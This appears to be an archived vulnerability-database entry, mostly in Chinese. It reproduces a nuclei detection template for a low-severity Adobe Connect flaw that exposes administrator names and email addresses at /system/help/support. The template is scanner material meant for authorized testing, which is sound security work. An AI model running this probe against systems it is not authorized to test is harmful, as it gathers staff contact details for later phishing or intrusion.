---
title: 'adobe-connect-username-exposure: Adobe Connect Username Exposure'
cve: ''
severity: 低危
type: ''
vendor: adobe
product: Adobe Connect
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/adobe/adobe-connect-username-exposure.yaml
biupoc_url: https://poc.biu.life/ti/9SsFdoyYt8KxeDWQbRdgJtePDt4iV3BR7EfocqhiOYCZCKKvPAJ15GgeFkQo4L4NIXCLmI7V4XcZwv1-r_wFO5QmX14-o4jm
references:
- https://h4shur.medium.com/adobe-connect-10-username-disclosure-4608fec0b23e
- https://www.exploit-db.com/exploits/49550
- https://s4e.io/tools/adobe-connect-username-exposure-vulnerability-scanner
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/adobe-connect-username-exposure.yaml
- https://www.researchgate.net/publication/351787110_Adobe_Connect_10_-Username_Disclosure_Local_Route_Disclosure
---

# adobe-connect-username-exposure: Adobe Connect Username Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9SsFdoyYt8KxeDWQbRdgJtePDt4iV3BR7EfocqhiOYCZCKKvPAJ15GgeFkQo4L4NIXCLmI7V4XcZwv1-r_wFO5QmX14-o4jm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Adobe Connect
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe Connect Username is exposed.

## PoC

```yaml
id: adobe-connect-username-exposure

info:
  name: Adobe Connect Username Exposure
  author: dhiyaneshDk
  severity: low
  description: Adobe Connect Username is exposed.
  reference:
    - https://packetstormsecurity.com/files/161345/Adobe-Connect-10-Username-Disclosure.html
  metadata:
    max-request: 1
  tags: adobe,disclosure,packetstorm,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/system/help/support"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'Administrators name:'
          - 'Support Administrators email address:'
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d1c1cb084f7dd649a6b6ab633369f50b3d1004a7dd6fc80008aa6450bd4b50e002201b6d26e84027de48e012fb6abb61527c9b90fe6de1c0f78096e0bc0427d66486:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_adobe-connect-username-exposure-adobe-connect-username-exposure.yaml`](../../pocs/2025/2025_adobe-connect-username-exposure-adobe-connect-username-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/adobe/adobe-connect-username-exposure.yaml
- https://h4shur.medium.com/adobe-connect-10-username-disclosure-4608fec0b23e
- https://www.exploit-db.com/exploits/49550
- https://s4e.io/tools/adobe-connect-username-exposure-vulnerability-scanner
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/adobe-connect-username-exposure.yaml
- https://www.researchgate.net/publication/351787110_Adobe_Connect_10_-Username_Disclosure_Local_Route_Disclosure
